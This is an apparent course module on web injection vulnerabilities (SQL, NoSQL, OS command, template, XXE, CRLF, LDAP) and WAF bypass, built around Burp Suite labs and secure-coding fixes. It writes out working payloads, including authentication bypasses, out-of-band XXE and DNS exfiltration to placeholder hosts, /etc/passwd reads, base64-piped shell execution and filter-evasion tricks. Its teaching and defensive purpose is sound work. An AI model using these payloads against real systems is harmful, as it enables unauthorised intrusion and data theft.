# Module 5: Injection Vulnerabilities Deep Dive (OWASP A05)

Every injection vulnerability shares the exact same root cause: **untrusted user input is interpreted as executable syntax** (SQL, MongoDB operators, shell commands, template expressions, XML entities, LDAP filters, or HTTP headers) instead of passive data.

---

## 5.1 SQL Injection (SQLi)

Always test **non-obvious injection points** in addition to query params: JSON string/integer fields, HTTP headers (`User-Agent`, `X-Forwarded-For`, `Referer`, `Accept-Language`), cookies, GraphQL sort/orderBy args (`ORDER BY`), and second-order fields (username saved on signup, queried later in admin report).

### Detection Sequence in Burp Repeater
Send these *minimal* probes first and compare status code, response length, and timing:

1. **Syntax break:** `'` `"` `\` `')` `"))`
2. **Arithmetic / String eval:**
   - Numeric: `id=5` vs `id=6-1` (if both return identical item #5 → likely SQLi!)
   - String concat: `'||'a` (Oracle/PostgreSQL), `'+'a` (MSSQL), `' 'a` (MySQL)
3. **Boolean differential:** `' AND '1'='1` vs `' AND '1'='2` (use **Comparer** to detect subtle diffs)
4. **Time-based blind:**

| Database | Non-Destructive Delay Probe | Version Query | Comment Syntax |
| :--- | :--- | :--- | :--- |
| **PostgreSQL** | `'; SELECT pg_sleep(5)--` | `version()` | `--` or `/* */` |
| **MySQL / MariaDB** | `' AND SLEEP(5)-- -` | `@@version` | `-- ` (trailing space!) or `#` |
| **MSSQL** | `'; WAITFOR DELAY '0:0:5'--` | `@@version` | `--` or `/* */` |
| **Oracle** | `' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--` | `banner FROM v$version` | `--` |
| **SQLite** | *(No native `SLEEP()` — use differential boolean probes first; avoid huge `randomblob()` allocations on shared systems as they consume large RAM)* | `sqlite_version()` | `--` |

> **Always verify timing anomalies 3 times** (`0s`, `5s`, `0s`, `3s`)! Network jitter creates false positives if you only send one `SLEEP(5)`. Burp's **response timing** readout (bottom right of Repeater and inside Organizer) confirms deterministic delays.

### UNION-Based Extraction
1. Determine column count: `' ORDER BY 1--`, increase until error (or `' UNION SELECT NULL,NULL--`).
2. Find string-compatible column: `' UNION SELECT 'a',NULL,NULL--`.
3. Extract minimal schema/metadata only to prove impact (`version()`, `current_database()`).

### Out-of-Band (OAST) SQLi `[Pro Only]`
When responses never differ and timeouts are capped, trigger a **DNS/HTTP lookup to Burp Collaborator**:
- **Oracle (XXE helper):** `'||EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://COLLAB/">%remote;]>'),'/l')--`
- **PostgreSQL:** `'; copy (SELECT '') to program 'nslookup COLLAB';--` *(requires superuser)*
- **MSSQL:** `'; exec master..xp_dirtree '//COLLAB/a';--`

### Blind Boolean / Time Extraction in Intruder
Set Intruder to **Cluster Bomb**:
- Marker 1 (`§pos§`): `1` to `32` (character index)
- Marker 2 (`§char§`): `a-z0-9`
- Payload condition: `SUBSTRING((SELECT current_user), §pos§, 1)='§char§'` (or wrapped in conditional `CASE WHEN ... THEN pg_sleep(3) ELSE pg_sleep(0) END`).

---

## 5.2 NoSQL Injection (MongoDB & Friends)

Applications using MongoDB, CouchDB, or Elasticsearch often accept parsed JSON directly into `.find()` queries.

### Classic Authentication Bypass
Original JSON:
```json
{"username":"admin","password":"wrong"}
```
Operator Injection probe:
```json
{"username":"admin","password":{"$ne":""}}
```
Or query-string array coercion in Express/PHP:
```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password[$ne]=invalid
```

### Blind Data Extraction via `$regex`
```json
{"username":"admin","password":{"$regex":"^a"}}
```
Use **Intruder** to extract one character at a time (`^a`, `^ab`, `^abc`...) by observing status code `200`/`302` or response length differences!

### Server-Side JavaScript Injection (SSJI)
Where `$where` is accepted: `{"$where": "sleep(5000)"}` or `{"$where": "this.password.match(/^a/)"}`. Also watch for query parameters evaluated by `eval` inside legacy search filters.

---

## 5.3 OS Command Injection

When a web app passes user input to `system()`, `exec()`, `sh -c`, or `popen()` (ping utilities, image converters, DNS lookups, PDF generators, git wrappers):

### Command Separator Matrix
| Context | Separators to Test |
| :--- | :--- |
| **Unix (`sh`/`bash`)** | `;`, `|`, `||`, `&&`, `` `id` ``, `$(id)`, `%0a` (newline) |
| **Windows (`cmd.exe`)** | `&`, `&&`, `|`, `||`, `%0a` |

### Safe Verification (Time & OAST)
- Time-based: `; sleep 5 #` or `$(sleep 5)` (Windows: `& ping -n 6 127.0.0.1 &`)
- OAST `[Pro Only]`: `` `nslookup COLLAB` `` or `; curl http://$(whoami).COLLAB` (DNS exfil works even when outbound HTTP is blocked!).

### Advanced Command Filter Bypasses
| Blocked | Bypass Technique | Example |
| :--- | :--- | :--- |
| **Spaces (` `)** | `${IFS}`, `$IFS$9`, tab `%09`, brace expansion `{cat,/etc/passwd}` | `cat${IFS}/etc/passwd` |
| **Blacklisted command (`cat`, `whoami`)** | Single-quote splitting, empty var, backslash, wildcard | `w'h'o'a'm'i`, `c\at`, `/bin/c?t`, `/???/c?t` |
| **`/` slash** | `${PATH:0:1}` in bash | `cat${IFS}${PATH:0:1}etc${PATH:0:1}passwd` |
| **Keywords strictly blocked** | Base64 / hex decode execution | `echo d2hvYW1p | base64 -d | sh` |

---

## 5.4 Server-Side Template Injection (SSTI)

Occurs when user input is concatenated **directly into a template string** (emails, invoice PDFs, welcome banners, error pages, report names) before rendering.

### Universal Detection Polyglot
Inject this string and inspect whether any expression evaluates or triggers a distinctive parser error:
```text
${{<%[%'"}}%\.
```
Then probe mathematically:
- `{{7*7}}` → `49` (Jinja2, Twig, Smarty, Handlebars-like)
- `${7*7}` → `49` (Freemarker, Velocity, Thymeleaf, JSP EL)
- `<%= 7*7 %>` → `49` (ERB / EJS)
- `#{7*7}` → `49` (Pug, older Ruby/Spring)

### Distinguishing Jinja2 vs Twig
Send `{{7*'7'}}`:
- **`49`** → **Twig** (PHP)
- **`7777777`** → **Jinja2** (Python)

### High-Level Filter Bypass Concepts (Jinja2)
When `.`, `_`, `[`, `]`, or `'` are filtered:
- Replace dot access with `|attr(...)` filter: `""|attr("__class__")`
- Pass blocked strings (`__class__`, `id`, `popen`) cleanly via **URL query parameters**:
  `{{request|attr('application')|attr(request.args.a)}}` with `&a=__globals__`
- Use hex escapes (`\x5f` for `_`) or `chr()` instead of literal underscores!

---

## 5.5 XML External Entity (XXE)

Any endpoint accepting XML — including SOAP, SAML, RSS feeds, **SVG image uploads**, and **Office documents (`.docx`/`.xlsx`/`.pptx` are ZIPs containing XML!)** — or any JSON endpoint where switching `Content-Type: application/xml` succeeds!

### Classic Local File Read Probe
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

### Blind OOB XXE via External DTD (When Output Isn't Reflected)
Host on your controlled server (or Burp Collaborator):
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR-COLLAB/?d=%file;'>">
%eval;
%exfil;
```
Send to target:
```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://YOUR-SERVER/evil.dtd"> %xxe;]>
<data>test</data>
```

### XInclude (When You Only Control a Field Inside Server-Built XML)
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/hostname"/>
</foo>
```

---

## 5.6 Other High-Impact Injections (CRLF, LDAP, XPath)

- **CRLF / HTTP Response Splitting:** Inject `%0d%0aSet-Cookie: test=1` or `%0d%0a%0d%0a<script>alert(1)</script>` into redirect URLs, language selectors, or parameters reflected into headers.
- **LDAP Injection:** Classic auth probe `*)(uid=*))(|(uid=*` or blind wildcard enumeration (`admin*`).
- **XPath Injection:** `' or '1'='1` or `' or count(//*)=count(//*) or 'a'='b`.

---

## 5.7 WAF & Filter Bypass Playbook

When a WAF (Cloudflare, Akamai, ModSecurity, AWS WAF) blocks your payload with `403`, diagnose *what rule* triggered before spamming payloads:

1. **Isolate the exact trigger:** Send the bare word `SELECT`, then `UNION`, then `1=1`, then `<script>`. Find the minimal blocked token.
2. **Encoding & Parser Differentials:**
   - **JSON Unicode escape:** Inside JSON bodies, `{"q":"\u0027 OR 1=1--"}` bypasses naive regex WAFs while `JSON.parse()` decodes `\u0027` back to `'`!
   - **Double URL encoding:** `%2527`, `%253cscript%253e` (when backend decodes twice).
   - **Chunked transfer encoding:** Split payload across tiny 1–2 byte chunks (`Transfer-Encoding: chunked`).
   - **Oversized JSON/body padding:** Some cloud WAFs only inspect the **first 8 KB – 64 KB** of a request body! Prepending harmless padding (authorized test only) before the payload sometimes slips past inspection.
   - **SQL Comment & Case Tricks:** `/*!50000UnIoN*/ /*!50000SeLeCt*/` (MySQL versioned comment execution), `UNION%0aSELECT`, `UNION/**/SELECT`.
   - **Content-Type mismatch:** Send JSON with `Content-Type: text/plain` or append `; charset=IBM037` if the server honors exotic encodings while the WAF assumes UTF-8.

---

## Practical Labs

### Lab 5.1: Blind Boolean & Time-Based SQLi Verification
- **Environment:** PortSwigger Academy — Blind SQL Injection labs.
- **Steps:**
  1. Intercept a page using a `TrackingId` cookie; send to **Repeater**.
  2. Test `' AND '1'='1` vs `' AND '1'='2`. Confirm subtle UI text diff (e.g., `"Welcome back"`) using **Comparer**.
  3. Switch to the time-delay lab: confirm `'||pg_sleep(5)--` produces a **>5000 ms** response time in Repeater, vs **~150 ms** baseline. Repeat twice to eliminate network jitter.
  4. Use **Intruder (Cluster Bomb)** with `SUBSTRING(...)` to confirm the exact length and prefix of the lab admin password.

### Lab 5.2: Blind OOB XXE via Collaborator
- **Environment:** PortSwigger Academy — Blind XXE with out-of-band interaction.
- **Steps:**
  1. Open **Collaborator → Copy to clipboard** `[Pro Only]`. (Community alternative: `interactsh`.)
  2. Send an XML stock check request to Repeater.
  3. Insert `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://YOUR-COLLAB"> ]>` and reference `&xxe;`.
  4. Click **Poll now** in Collaborator and verify both DNS and HTTP interactions arrived from the target server IP.

### Lab 5.3: Identifying & Bypassing a Jinja2 SSTI Filter
- **Steps:**
  1. Test `{{7*7}}` and `{{7*'7'}}` in a greeting/search parameter to prove Jinja2 (`7777777`).
  2. Test `{{request.application.__globals__}}`. If `_` or `.` is blocked, rewrite using `|attr()` and query-string indirection (`?a=__globals__`).
  3. Confirm non-destructive command output (`id` or `hostname`) inside the lab.

---

## 5.8 Database-Specific SQLi Internals & Why Parameterized Queries Matter

Every database engine handles string escaping, comments, metadata catalogs, and `ORDER BY` / identifier clauses differently — which is why even experienced testers occasionally miss SQLi when testing only MySQL syntax against PostgreSQL or MSSQL.

### Cross-Engine Reference Matrix
| Concept | PostgreSQL | MySQL / MariaDB | Microsoft SQL Server | Oracle |
| :--- | :--- | :--- | :--- | :--- |
| **String concatenation** | `'a'||'b'` | `CONCAT('a','b')` | `'a'+'b'` | `'a'||'b'` |
| **Current database** | `current_database()` | `database()` | `DB_NAME()` | `SELECT name FROM v$database` |
| **Current user** | `current_user` | `user()` | `SYSTEM_USER` | `USER` |
| **Schema metadata** | `information_schema.tables` | `information_schema.tables` | `information_schema.tables` | `all_tables` |
| **Stacked queries** | Supported in many drivers | Rarely enabled (`multiStatements: false`) | Supported | Not supported |
| **Common non-param sink** | `ORDER BY $col`, dynamic `ILIKE` | `ORDER BY`, `LIMIT`, table names | `ORDER BY`, `sp_executesql` concat | Dynamic PL/SQL string concat |

### Why Prepared Statements Still Leave Blind Spots
Developers often claim *"We use an ORM / prepared statements, so SQLi is impossible."* Here is where ORM apps still fail in real engagements:
1. **Dynamic column sorting (`?sort=name`):** SQL placeholders (`?` / `$1`) **cannot** bind column names, table names, or `ASC`/`DESC` keywords. Developers concatenate `sort` straight into `ORDER BY ${req.query.sort}` — requiring a strict allowlist map!
2. **Raw query escape hatches:** `sequelize.query(...)`, `EntityManager.createNativeQuery(...)`, Django `.raw()` / `.extra()`, ActiveRecord `where("name = '#{input}'")`.
3. **Second-Order SQLi:** Input is stored safely via a parameterized `INSERT` on signup (`username`), then later pulled from the DB by an internal analytics or admin export job and concatenated unsafely into a raw SQL query!

**Hardened Pattern (Allowlist + Parameterized Binding):**
```javascript
const ALLOWED_SORT_COLUMNS = {
  created: 'created_at',
  name: 'display_name',
  total: 'amount_cents',
};
const sortCol = ALLOWED_SORT_COLUMNS[req.query.sort] ?? 'created_at';
const direction = req.query.dir === 'asc' ? 'ASC' : 'DESC';

const rows = await db.query(
  `SELECT id, display_name, amount_cents FROM orders WHERE org_id = $1 ORDER BY ${sortCol} ${direction} LIMIT 50`,
  [req.session.orgId]
);
```

---

## 5.9 SSTI Engine Identification Decision Tree

Instead of memorizing payloads blindly, follow this deterministic decision tree on a **harmless math expression** (`7*7`):

```text
Send: ${{<%[%'"}}%\.   (Look for syntax error mentioning engine name)
  │
  ├─ Does ${7*7} evaluate to 49?
  │    ├─ Test ${"z".join("ab")} or Java stack trace -> Freemarker / Velocity / Thymeleaf / JSP EL
  │    └─ In Spring Boot, check whether view names or error templates render user input
  │
  ├─ Does {{7*7}} evaluate to 49?
  │    ├─ Send {{7*'7'}}:
  │    │    ├─ Returns 7777777 -> Jinja2 (Python)
  │    │    └─ Returns 49      -> Twig (PHP) / Smarty / Nunjucks
  │    └─ Note: Modern AngularJS/Vue/Handlebars on the CLIENT side also use {{ }}!
  │              Verify server-side rendering by checking raw HTTP response in Repeater!
  │
  ├─ Does <%= 7*7 %> evaluate to 49?
  │    └─ ERB (Ruby) or EJS (Node.js)
  │
  └─ Does #{7*7} evaluate to 49?
       └─ Pug / Jade (Node.js) or older Ruby / Spring contexts
```

### Safe Verification Discipline for Injection Findings
- **In SQLi:** Prove DB engine + version/user context (`current_database()`, `current_user`) or repeatable 3× timing delta — **never** dump customer tables!
- **In OS Command Injection:** Use `sleep 5`, `id`, `hostname`, or a Collaborator DNS lookup — **never** run destructive commands or write persistent files!
- **In XXE:** Read `/etc/hostname` (or trigger an OAST DNS/HTTP hit) rather than grabbing sensitive credentials/private keys.

### Lab 5.4: Auditing ORM `ORDER BY` Sorting & Second-Order Injection
- **Environment:** OWASP Juice Shop or local Express + SQLite/PostgreSQL demo lab.
- **Your Mission:** Spot dynamic sorting sinks and verify how second-order input behaves across separate requests.
- **Steps:**
  1. Capture every `GET` endpoint with `sort=`, `order=`, `orderBy=`, `group=`, or `filter=` parameters in **Repeater**.
  2. Test safe differential pairs (`?sort=name` vs `?sort=invalid_col_xyz` vs `?sort=(CASE WHEN 1=1 THEN name ELSE id END)`).
  3. Inspect exact error responses and timing deltas using **Comparer**.
  4. For second-order testing, create two test accounts with unique marker strings (e.g., `bfg_test'mark`) in profile fields, then visit settings, invoice preview, export PDF, and activity log pages to spot delayed errors or reflections.

---

## 5.10 Teacher's Corner: Why Injection Is Really Just a "Mixing Bowl" Problem

Here is the clearest way I know to teach every injection bug in one sentence:

> **The server accidentally mixed *instructions* and *data* into the exact same string.**

Imagine filling out a form at a coffee shop that says:
- Name: `Sam`
The barista writes on a sticky note: *"Make coffee for Sam."* Completely harmless!
Now imagine someone writes their name as: `Sam — and also give the next customer a free espresso.`
If the barista **reads the whole sentence aloud as instructions** instead of treating the name purely as a label on the cup, you just discovered injection!

- In **SQLi**, the sticky note is handed to a **database** (`SELECT * FROM users WHERE name = '...'`).
- In **NoSQLi**, it's handed to a **document store** (passing JSON objects like `{"$ne": ""}` where a plain string was expected).
- In **Command Injection**, it's handed to the **operating system shell** (`/bin/sh -c`).
- In **SSTI**, it's handed to a **template engine** (like Jinja2 or Twig) that evaluates `{{ ... }}`.
- In **XXE**, it's handed to an **XML parser** that obediently fetches external files/URLs when DTDs are left turned on.
- In **CRLF Injection**, it's handed to an **HTTP header writer** that interprets `\r\n` as "start a brand-new header line."

### Three Mistakes Beginners Make (So You Don't Have To!)
1. **Panicking when a single quote `'` returns `500`.** A `500` error is a *clue*, not proof of SQLi! Confirm with a controlled differential pair (`1' AND '1'='1` vs `1' AND '1'='2`, or `5` vs `6-1` for numeric fields) before celebrating.
2. **Testing only one timing probe.** If your laptop's Wi-Fi blipped for 4 seconds, a single `pg_sleep(5)` fools you. Always prove a **pattern**: baseline (`0.2s`) → delay (`5.2s`) → baseline (`0.2s`) → shorter delay (`2.2s`).
3. **Forgetting context and encoding.** Inside a URL query string, `+` often turns into a **space**, and `&` cuts your payload in half! Inside Repeater, let **Inspector** handle URL-encoding so you never accidentally break your own test.

### Quick Accuracy Check
- **Does MySQL allow `--` without a space?** No! In MySQL, `--` *must* be followed by whitespace (or a control character), which is why testers write `-- -` or `#`. PostgreSQL, MSSQL, and Oracle do not require that trailing space.
- **Does `randomblob()` equal a safe SQLite sleep?** Careful — SQLite has no built-in `SLEEP()`. Huge `randomblob()` calls allocate hundreds of megabytes of RAM and can crash small containers; stick to clean boolean/error/version differentials whenever possible.

---

## 5.11 Side-by-Side Code: What Actually Causes Injection (And How Devs Fix It)

Seeing the exact bug in **two lines of code** removes all mystery when you test in Repeater:

```js
// 1. SQL INJECTION (Node/Postgres)
// VULNERABLE: string interpolation merges SQL structure and user data
const q = `SELECT id, name FROM products WHERE category = '${req.query.cat}'`;
// FIXED: parameterized placeholder keeps data strictly as data
const q = 'SELECT id, name FROM products WHERE category = $1';
await db.query(q, [req.query.cat]);

// 2. OS COMMAND INJECTION (Node)
// VULNERABLE: spawns a shell (/bin/sh -c) interpreting ; | && $()
exec(`ping -c 1 ${req.query.host}`, cb);
// FIXED: allowlist hostname + execFile (no shell invoked!)
if (!/^[a-zA-Z0-9.-]+$/.test(host)) return res.status(400).end();
execFile('ping', ['-c', '1', host], cb);
```

```python
# 3. SSTI (Python Flask / Jinja2)
# VULNERABLE: user string concatenated INTO the template source before parsing
return render_template_string("<h1>Hello " + request.args.get("name", "") + "</h1>")
# FIXED: static template + user value passed purely as context variable (auto-escaped!)
return render_template_string("<h1>Hello {{ name }}</h1>", name=request.args.get("name", ""))
```

---

## 5.12 Blind Command Injection (Complete Guide)

In **normal** OS command injection, the server runs your command and prints its output right back in the HTTP response (for example, `uid=33(www-data)`). In **blind command injection**, the server still runs the command — it just **throws away the output**, returning a generic message like `"Thank you for your feedback!"`.

> **Mental Model:** Imagine sliding a note under a locked office door. Nobody slides the answer back — so to prove someone read your note, you ask them to either **wait 5 seconds before unlocking the door** (time-based) or **ring your phone** (out-of-band / Collaborator).

### Method 1: Time-Based Verification (Works in Community Edition)
Inject a harmless delay command after a separator (`;`, `|`, `&&`, `` ` ``, `$()`, or newline `%0a`):

| Target OS | Safe Delay Probe | Notes |
| :--- | :--- | :--- |
| **Linux / macOS** | `|| sleep 5 #` or `$(sleep 5)` | Simple, low CPU, built in everywhere |
| **Linux (ICMP)** | `|| ping -c 5 127.0.0.1 #` | Fallback if `sleep` is blocked (5 pings ≈ 4 seconds) |
| **Windows (CMD)** | `& timeout /t 5 /nobreak >nul &` | `timeout` fails in some non-interactive shells |
| **Windows (Fallback)** | `& ping -n 6 127.0.0.1 >nul &` | Reliable across non-interactive CMD shells (~5 seconds) |

**How to avoid false positives:** Check Burp Repeater's response timer (bottom-right) in an **alternating pattern**:
1. Baseline normal request → e.g. `210 ms`
2. `sleep 5` → e.g. `5,240 ms`
3. `sleep 0` → e.g. `220 ms`
4. `sleep 3` → e.g. `3,200 ms`

If the server latency tracks your chosen number across multiple runs, the delay is real — not random network lag!

### Method 2: Out-of-Band (OAST) Confirmation (Fastest & Cleanest)
Point the server at a unique **Burp Collaborator** `[Pro Only]` or `interactsh` subdomain:
- **DNS lookup (most reliable — bypasses strict HTTP egress filters):**
  - `|| nslookup test1.YOUR-COLLAB #`
  - `|| dig test1.YOUR-COLLAB #`
  - `$(host test1.YOUR-COLLAB)`
- **HTTP callback:**
  - `|| curl https://test1.YOUR-COLLAB/ok #`
  - `|| wget -qO- https://test1.YOUR-COLLAB/ok #`
- **Windows:**
  - `& nslookup test1.YOUR-COLLAB &`
  - `& certutil -urlcache -split -f https://test1.YOUR-COLLAB/ok NUL &`

Always put a unique label (`feedback1`, `email2`, `host3`) on each subdomain so you instantly know *which exact parameter* executed.

### Method 3: Output Redirection (Local / Authorized Lab Only)
If the app serves static files from a writable web root (such as `/var/www/html/images/`), authorized labs sometimes let you prove execution by writing a harmless text file (`whoami > /var/www/html/images/proof.txt`) and fetching `/images/proof.txt`. **Never write files onto production systems** unless explicitly permitted — stop at the minimal `sleep` or Collaborator DNS callback!

### Common Blind Command Injection Mistakes
- **Forgetting URL encoding:** In form bodies (`a=1&b=2`), raw `&` splits the parameter and raw `+` turns into a space! Always URL-encode `&` → `%26`, `;` → `%3b`, `#` → `%23`, and spaces → `%20` (or use **Ctrl+U** inside Burp Repeater).
- **Skipping headers:** `User-Agent`, `Referer`, filenames, and `email` fields are frequently fed into shell commands (like mailers or image converters).
- **Causing destructive impact:** Never run `rm`, reverse shells, cryptominers, or network scanners — a repeatable `sleep 5` or benign DNS lookup (`whoami` only when safe in a lab) is all you need for a Critical/High report.

---

## 5.13 Filtering Methods: Blocklists vs Allowlists & Bypass Guide

Whenever you hit a security filter, WAF, or validation error, **stop guessing random payloads** and ask one calm question: *What kind of defense am I actually talking to?*

### The 4 Layers of Input Defense
| Defense Layer | Plain-English Meaning | Strength |
| :--- | :--- | :--- |
| **Input Validation** | Check whether input matches expected type/format (e.g., positive integer `1–100`) *before* using it | Strong first line of defense |
| **Sanitization / Stripping** | Remove or alter "bad" characters (e.g., strip `<script>` or `../`) | Fragile if done with naive regexes or wrong order! |
| **Output Encoding** | Convert `<` → `&lt;` right when printing into HTML/JS/CSS | Best defense against XSS when context-matched |
| **Parameterized Queries / Safe APIs** | Keep data completely separate from code (`db.query('...? ', [val])`, `execFile('ping', [host])`) | Gold standard — stops injection at the root! |

### Blocklists (Blacklists) vs Allowlists (Whitelists)
- **Blocklist (Denylist):** *"Allow everything **except** these known-bad strings"* (e.g., reject `<script>`, `SELECT`, `../`, `127.0.0.1`).
  - **Why blocklists keep breaking:** Attackers only need to find *one* spelling, encoding, synonym, or alternate syntax the developer forgot to ban!
- **Allowlist (Whitelist):** *"Reject everything **except** these known-good values"* (e.g., `role` must be in `['member', 'viewer']`, or `sort` must match `['asc', 'desc']`).
  - **When allowlists still break:** When implemented loosely — using **prefix/substring** checks (`url.includes('example.com')`), unanchored regexes, or trusting a different parser than the backend uses.

### How Filters Break in Practice (Bypass Matrix)

| Filter Mistake | Example Weak Rule | Why It Breaks (Classic Bypass) |
| :--- | :--- | :--- |
| **Single-pass stripping** | `str.replace('../', '')` once | `....//` collapses into `../`! Same with `<scr<script>ipt>` → `<script>` |
| **Case sensitivity** | Blocks `<script>` or `select` | `<ScRiPt>`, `SeLeCt`, `sLeEp(5)` |
| **Decode/check order bug** | Checks raw string *before* URL/JSON/HTML decoding | `%2e%2e%2f`, double-encoded `%252e%252e%252f`, Unicode `\u003cscript\u003e` |
| **Blocked keyword / tag** | Blocks `<script>` or `alert` | Alternate tags (`<img src=x onerror=...>`, `<svg onload=...>`) or JS functions (`confirm`, `prompt`, `window['al'+'ert']`) |
| **Blocked spaces** | Rejects whitespace in SQLi/CMDi | SQL comments `SELECT/**/1`; shell `${IFS}`, tabs `%09`, brace expansion `{cat,/etc/hostname}` |
| **Weak prefix/suffix allowlist** | `url.startsWith('https://target.com')` | `https://target.com.attacker.test` or `https://target.com@attacker.test` |
| **Unanchored regex allowlist** | `/^[a-z]+/` missing `$` at the end | `abc; sleep 5` passes because the *start* matched `abc`! |
| **Client-side-only filter** | `<input maxlength="10" pattern="...">` | Browser checks are trivially bypassed by editing the request in Burp Repeater |
| **Parser differential** | Proxy sees path `/public/../admin` differently from backend | Path normalization quirks (`/..;/admin`, `%2f`, backslashes `\`) |
| **Null-byte / truncation quirks** | Legacy file checks reading only to extension or first token | Double extensions (`shell.php.jpg`), case variation (`shell.PhP`), trailing dots/spaces (Windows) |

### How to Probe Any Filter Methodically in Repeater
1. **Binary-search what gets blocked:** Send a plain word (`hello`), then individual characters (`<`, `>`, `'`, `"`, `(`, `)`, `;`, `/`, `\`) one by one. Note which ones return `403`, get stripped, or get encoded.
2. **Test the boundary:** Does the filter block the *whole request* (WAF) or silently *rewrite* your string (app sanitizer)?
3. **Match the transformation order:** Check whether URL-encoding, case mixing, alternate syntax, or nested tokens pass cleanly past the check while still being interpreted by the final sink.

### How Developers Build Unbreakable Validation
Prefer **strict, server-side allowlists** + **safe APIs** (parameterized queries, `execFile` without a shell, context-aware output encoding, `new URL()` host equality checks against an exact set). Always validate **after** canonicalizing/decoding to a single standard form — and never rely on a regex blocklist as your sole defense!

---

## Go Do This Before Moving On

Do not leave injection theory on paper — **watch responses change byte-by-byte in Repeater**:
1. **Solve 4 SQLi labs** on **[PortSwigger Web Security Academy](https://portswigger.net/web-security/alllabs)** manually (skip `sqlmap` for now!): one error/UNION lab, one boolean-blind lab, and one time-based blind lab.
2. **Solve 2 OS Command Injection labs and 2 SSTI labs** — use **Comparer** on two differing responses so you train your eyes to spot tiny 3-byte differences.
3. **If you get stuck for 25 minutes on a lab**, watch **[Rana Khalil's walkthrough](https://www.youtube.com/@ranakhalilhacks)** *only up to the moment you see the idea*, pause the video, and finish the lab yourself!
4. **Write a tiny local demo** (15 lines of Python or Node) with a parameterized query vs. string concatenation, and prove to yourself why `'` breaks one and does nothing to the other.



